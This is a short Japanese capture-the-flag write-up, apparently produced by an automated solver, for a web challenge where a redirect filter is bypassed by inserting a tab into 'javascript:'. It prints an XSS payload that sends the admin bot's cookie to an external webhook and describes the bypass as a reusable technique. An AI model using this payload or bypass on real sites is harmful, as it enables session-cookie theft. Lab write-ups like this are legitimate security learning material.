# You are being redirected

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily 2026-02 |
| 問題番号 | you-are-being-redirected |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-29 01:46 JST） |
| Flag | `⟦answer:alpacahack-daily-2026-02/you-are-being-redirected.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | xss, url-parsing |
| 問題URL | https://alpacahack.com/daily/challenges/you-are-being-redirected |
| METIS run | `6619b946bae3449eae701fb69f3c14e2` |

## 概要

リダイレクトページの禁止語検査（javascript など）が生の文字列に対して行われ、URL の解析ではタブが取り除かれる。java<TAB>script: が通り、ボットの Cookie を外部に送れる。

## 解法

管理者ボットに redirect?to=java%09script:location='受信先?c='+encodeURIComponent(document.cookie) を訪問させ、利用者が用意した webhook で FLAG Cookie を受け取った。

## 学び・再利用できる手法

外部の受信先は参加者が用意する（今回は webhook.site）。

- **URL 解析がタブや改行を取り除くことを使って javascript: の禁止を回避する**（web）: WHATWG URL はタブと改行を除去する。文字列で禁止語を検査してから URL に渡すと、java%09script: が javascript: になる。
  - 適用条件: 遷移先の禁止語を includes で検査し、その後 new URL で解析する

## 参考

- https://alpacahack.com/daily/challenges/you-are-being-redirected

## METISの記録

- 期間: 2026-11-29 00:45 JST 〜 2026-11-29 01:46 JST
- 使用アクション数: 3（official_flag_submission_browser ×1, read_only_artifact_analysis ×1, scoped_web_requests ×1）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-29 01:46 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 391,120 | `716e0a961a3cc3c8f43f6fb045d0be55bb61a69a11cd98a59bea32795507c767` |
| 01-00-you-are-being-redirected.tar.gz | 24,247 | `c555c31be849a9b69fa0f4c8625b883c8fe69ce98b27cad1e2edfe12320f6ff2` |
| .metis-web/15688df01f5246c4aac224cc3ace2626.bin | 2 | `565339bc4d33d72817b583024112eb7f5cdf3e5eef0252d6ec1b9c9a94e12bb3` |

<sub>METIS writeup — 更新: 2026-11-29 07:52 JST</sub>
